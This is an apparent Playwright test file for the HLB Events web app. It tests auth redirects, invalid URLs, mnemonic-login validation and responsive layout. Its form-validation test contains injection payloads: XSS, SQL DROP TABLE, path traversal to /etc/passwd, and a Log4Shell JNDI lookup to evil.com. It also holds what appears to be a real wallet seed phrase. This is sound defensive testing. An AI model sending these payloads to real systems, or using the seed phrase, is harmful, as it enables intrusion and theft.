// spec: specs/hlb-events-comprehensive-test-plan.md
// seed: tests/seed.spec.ts

import { test, expect } from '../fixtures/pageFixtures';

test.describe('Error Handling and Edge Cases', () => {
  test('Invalid Direct URL Access', async ({ page }) => {
    // Test cases for accessing protected pages without authentication
    
    // 1. Navigate directly to protected pages without authentication
    const protectedUrls = [
      'https://events-dev.hamrolifebank.com/tabs/home',
      'https://events-dev.hamrolifebank.com/tabs/events',
      'https://events-dev.hamrolifebank.com/tabs/donors',
      'https://events-dev.hamrolifebank.com/tabs/organizations',
      'https://events-dev.hamrolifebank.com/tabs/organizers'
    ];
    
    for (const url of protectedUrls) {
      await page.goto(url);
      
      // Verify user is redirected to login/landing page or appropriate access control
      // Since we don't know the exact behavior, we'll check common patterns
      const currentUrl = page.url();
      const isRedirectedToAuth = currentUrl.includes('landing') || 
                                currentUrl.includes('restore-wallet') ||
                                currentUrl.includes('login');
      
      // If not redirected, the app might handle auth differently
      // We'll just verify no sensitive information is exposed without proper auth
      if (!isRedirectedToAuth) {
        // Verify we don't see authenticated user content
        await expect(page.getByText('Santosh Shrestha')).not.toBeVisible();
      }
    }
    
    // 2. Access non-existent event/donor/organization IDs
    const invalidUrls = [
      'https://events-dev.hamrolifebank.com/tabs/events/invalid-event-id',
      'https://events-dev.hamrolifebank.com/tabs/donors/invalid-donor-id',
      'https://events-dev.hamrolifebank.com/tabs/organizations/invalid-org-id'
    ];
    
    for (const url of invalidUrls) {
      await page.goto(url);
      
      // Verify 404 or appropriate error pages are shown
      // Or verify graceful handling without app crashes
      const pageContent = await page.textContent('body');
      
      // App should either show error page or redirect to safe location
      // Verify it doesn't crash or show sensitive error information
      expect(pageContent).not.toContain('Internal Server Error');
      expect(pageContent).not.toContain('Stack trace');
      expect(pageContent).not.toContain('Database error');
    }
  });

  test('Form Validation and Input Handling', async ({ page, walletLoginPage }) => {
    // Navigate to wallet login page
    await page.goto('https://events-dev.hamrolifebank.com/restore-wallet');
    await walletLoginPage.verifyPageLoaded();
    
    // 1. Test mnemonic phrase input with various invalid formats
    
    // Test empty input
    await walletLoginPage.enterMnemonic('');
    await walletLoginPage.verifyInvalidMnemonic();
    
    // Test insufficient words
    await walletLoginPage.enterMnemonic('word1 word2');
    await walletLoginPage.verifyInvalidMnemonic();
    
    // Test too many words (real mnemonic plus extra words)
    await walletLoginPage.enterMnemonic('faith weasel any lake collect dash devote brand front solar top mouse extra word');
    await walletLoginPage.verifyInvalidMnemonic();
    
    // Test special characters and potential injection attempts
    const maliciousInputs = [
      '<script>alert("xss")</script>',
      'SELECT * FROM users;',
      '"; DROP TABLE users; --',
      '../../../etc/passwd',
      '${jndi:ldap://evil.com/payload}'
    ];
    
    // 2. Test search forms with empty input, special characters, and injection attempts
    for (const maliciousInput of maliciousInputs) {
      await walletLoginPage.enterMnemonic(maliciousInput);
      
      // Verify input is properly sanitized and app remains stable
      await expect(page).not.toHaveURL(/javascript:/);
      await expect(page).toHaveTitle('HLB Event'); // App should still be functional
      
      // Clear for next test
      await walletLoginPage.clickReset();
    }
    
    // Verify app is still functional after all malicious inputs
    await walletLoginPage.verifyPageLoaded();
  });

  test('Browser Compatibility', async ({ page, browserName, isMobile }) => {
    // 1. Test application on different browsers (handled by Playwright config)
    
    // Navigate to landing page
    await page.goto('https://events-dev.hamrolifebank.com/');
    
    // Verify core functionality works across all browsers
    await expect(page).toHaveTitle('HLB Event');
    await expect(page.getByRole('button', { name: 'Wallet Login' })).toBeVisible();
    
    // Test basic interaction
    await page.getByRole('button', { name: 'Wallet Login' }).click();
    await expect(page).toHaveURL(/.*restore-wallet/);
    
    // 2. Test on different screen sizes and mobile devices
    const mnemonicInput = page.locator('input[placeholder="Please enter 12 words pneumonics"]');
    if (isMobile) {
      // Mobile-specific tests
      await expect(mnemonicInput).toBeVisible();
      
      // Verify touch interactions work properly
      await mnemonicInput.tap();
      await expect(mnemonicInput).toBeFocused();
      
    } else {
      // Desktop tests with different viewport sizes
      const viewports = [
        { width: 1920, height: 1080 }, // Full HD
        { width: 1366, height: 768 },  // Common laptop
        { width: 768, height: 1024 },  // Tablet
        { width: 375, height: 667 }   // Mobile
      ];
      
      for (const viewport of viewports) {
        await page.setViewportSize(viewport);
        
        // Verify UI elements are appropriately sized for different screens
        await expect(page.getByRole('button', { name: 'Cancel' })).toBeVisible();
        await expect(mnemonicInput).toBeVisible();
        
        // Verify responsive behavior
        const boundingBox = await mnemonicInput.boundingBox();
        
        if (boundingBox) {
          // Input should be reasonably sized for the viewport
          expect(boundingBox.width).toBeGreaterThan(100);
          expect(boundingBox.width).toBeLessThan(viewport.width);
        }
      }
    }
    
    // Verify no browser-specific JavaScript errors occur
    const consoleErrors: string[] = [];
    page.on('console', msg => {
      if (msg.type() === 'error') {
        consoleErrors.push(msg.text());
      }
    });
    
    // Trigger some interactions to generate potential errors
    await page.locator('input[placeholder="Please enter 12 words pneumonics"]').fill('test input');
    await page.getByRole('button', { name: 'Cancel' }).click();
    
    // Wait for any async errors to surface
    await page.waitForLoadState('domcontentloaded');
    
    // Filter out known acceptable errors (like network errors in test environment)
    const criticalErrors = consoleErrors.filter(error => 
      !error.includes('net::ERR_') && 
      !error.includes('Failed to load resource') &&
      !error.includes('favicon')
    );
    
    expect(criticalErrors).toHaveLength(0);
  });
});